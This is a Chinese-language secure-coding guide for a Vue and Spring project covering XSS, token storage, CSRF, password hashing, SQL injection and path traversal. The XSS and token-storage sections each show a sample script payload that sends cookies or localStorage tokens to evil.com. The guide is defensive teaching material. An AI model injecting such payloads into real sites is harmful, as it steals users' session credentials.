# 安全最佳实践指南

## XSS 攻击防护

### 什么是 XSS 攻击？

XSS（Cross-Site Scripting，跨站脚本攻击）是一种代码注入攻击。攻击者通过在网页中注入恶意脚本，当其他用户浏览该网页时，恶意脚本会在用户浏览器中执行。

### XSS 攻击示例

```javascript
// 危险：直接使用用户输入
<div v-html="userInput"></div>

// 如果 userInput 是：
"<script>fetch('http://evil.com/steal?cookie=' + document.cookie)</script>"

// 脚本会执行，Cookie 被盗
```

### 防护措施

#### 1. 使用 Vue 的插值语法（自动转义）

```vue
<!-- ✅ 安全：Vue 会自动转义 -->
<div>{{ userInput }}</div>

<!-- ❌ 危险：不会转义 -->
<div v-html="userInput"></div>
```

#### 2. 使用 XSS 防护工具

```javascript
import { escapeHtml, cleanXSS } from '@/utils/xss'

// 转义 HTML
const safe = escapeHtml(userInput)

// 清理 XSS 代码
const cleaned = cleanXSS(userInput)
```

#### 3. 使用安全指令

```vue
<template>
  <!-- 使用自定义安全指令 -->
  <div v-safe-html="userInput"></div>
</template>

<script setup>
import { vSafeHtml } from '@/utils/xss'
</script>
```

## Token 安全存储

### 问题：localStorage 的 XSS 风险

```javascript
// ❌ 不安全：XSS 可以读取 localStorage
localStorage.setItem('token', token)

// 攻击者可以通过 XSS 窃取
<script>
  fetch('http://evil.com/steal?token=' + localStorage.getItem('token'))
</script>
```

### 解决方案：使用 sessionStorage + HttpOnly Cookie

```javascript
// ✅ 更安全：使用 sessionStorage
import { TokenStorage } from '@/utils/security'

// 保存 Token
TokenStorage.set(token)

// 获取 Token
const token = TokenStorage.get()

// 删除 Token
TokenStorage.remove()
```

### 最佳方案：HttpOnly Cookie（后端设置）

```java
// 后端设置 HttpOnly Cookie
Cookie cookie = new Cookie("token", token);
cookie.setHttpOnly(true);  // JavaScript 无法访问
cookie.setSecure(true);    // 仅 HTTPS 传输
cookie.setPath("/");
response.addCookie(cookie);
```

## 输入验证

### 前端验证

```javascript
import { InputValidator } from '@/utils/security'

// 验证用户名
if (!InputValidator.isValidUsername(username)) {
  ElMessage.error('用户名格式不正确')
  return
}

// 验证密码
const result = InputValidator.validatePassword(password)
if (!result.valid) {
  ElMessage.error(result.message)
  return
}

// 验证邮箱
if (!InputValidator.isValidEmail(email)) {
  ElMessage.error('邮箱格式不正确')
  return
}
```

### 后端验证（必须）

```java
@Data
public class UserRegisterDTO {
    @NotBlank(message = "用户名不能为空")
    @Size(min = 3, max = 20, message = "用户名长度必须在3-20个字符之间")
    @Pattern(regexp = "^[a-zA-Z0-9_]+$", message = "用户名只能包含字母、数字和下划线")
    private String userName;
    
    @NotBlank(message = "密码不能为空")
    @Size(min = 6, max = 20, message = "密码长度必须在6-20个字符之间")
    private String password;
}
```

## 密码安全

### ❌ 不安全：MD5 加密

```java
// MD5 已被破解，不安全
String password = DigestUtil.md5Hex(rawPassword);
```

### ✅ 安全：BCrypt 加密

```java
@Autowired
private PasswordEncoder passwordEncoder;

// 注册时加密
String hashedPassword = passwordEncoder.encode(rawPassword);

// 登录时验证
boolean matches = passwordEncoder.matches(rawPassword, hashedPassword);
```

### BCrypt 的优势

1. **自动加盐**：每次加密结果不同
2. **计算成本可调**：防止暴力破解
3. **单向加密**：无法解密
4. **行业标准**：广泛使用

## CSRF 防护

### 什么是 CSRF？

CSRF（Cross-Site Request Forgery，跨站请求伪造）是一种攻击方式，攻击者诱导用户在已登录的网站上执行非预期的操作。

### 防护措施

```javascript
import { CSRFToken } from '@/utils/security'

// 生成 CSRF Token
const token = CSRFToken.generate()
CSRFToken.set(token)

// 在请求中携带
axios.post('/api/sensitive-action', data, {
  headers: {
    'X-CSRF-Token': CSRFToken.get()
  }
})
```

## 安全响应头

后端已自动添加以下安全响应头：

```
X-Content-Type-Options: nosniff
X-Frame-Options: DENY
X-XSS-Protection: 1; mode=block
Content-Security-Policy: ...
Referrer-Policy: strict-origin-when-cross-origin
```

## 常见安全漏洞

### 1. SQL 注入

```java
// ❌ 危险：字符串拼接
String sql = "SELECT * FROM users WHERE username = '" + username + "'";

// ✅ 安全：使用参数化查询（MyBatis-Plus 自动处理）
LambdaQueryWrapper<UserInfo> query = new LambdaQueryWrapper<>();
query.eq(UserInfo::getUserName, username);
```

### 2. 路径遍历

```java
// ❌ 危险：直接使用用户输入
File file = new File("/uploads/" + filename);

// ✅ 安全：验证文件名
if (filename.contains("..") || filename.contains("/")) {
    throw new SecurityException("非法文件名");
}
```

### 3. 敏感信息泄露

```java
// ❌ 危险：返回完整错误信息
catch (Exception e) {
    return e.getMessage();  // 可能泄露系统信息
}

// ✅ 安全：返回通用错误信息
catch (Exception e) {
    log.error("操作失败", e);
    return "操作失败，请稍后重试";
}
```

## 安全检查清单

- [ ] 所有用户输入都经过验证和清理
- [ ] 使用 BCrypt 加密密码
- [ ] Token 存储在 sessionStorage 或 HttpOnly Cookie
- [ ] 启用 XSS 过滤器
- [ ] 添加安全响应头
- [ ] 使用参数化查询防止 SQL 注入
- [ ] 限制文件上传类型和大小
- [ ] 实现请求频率限制
- [ ] 记录安全相关日志
- [ ] 定期更新依赖包

## 参考资源

- [OWASP Top 10](https://owasp.org/www-project-top-ten/)
- [Vue.js 安全最佳实践](https://vuejs.org/guide/best-practices/security.html)
- [Spring Security 文档](https://spring.io/projects/spring-security)
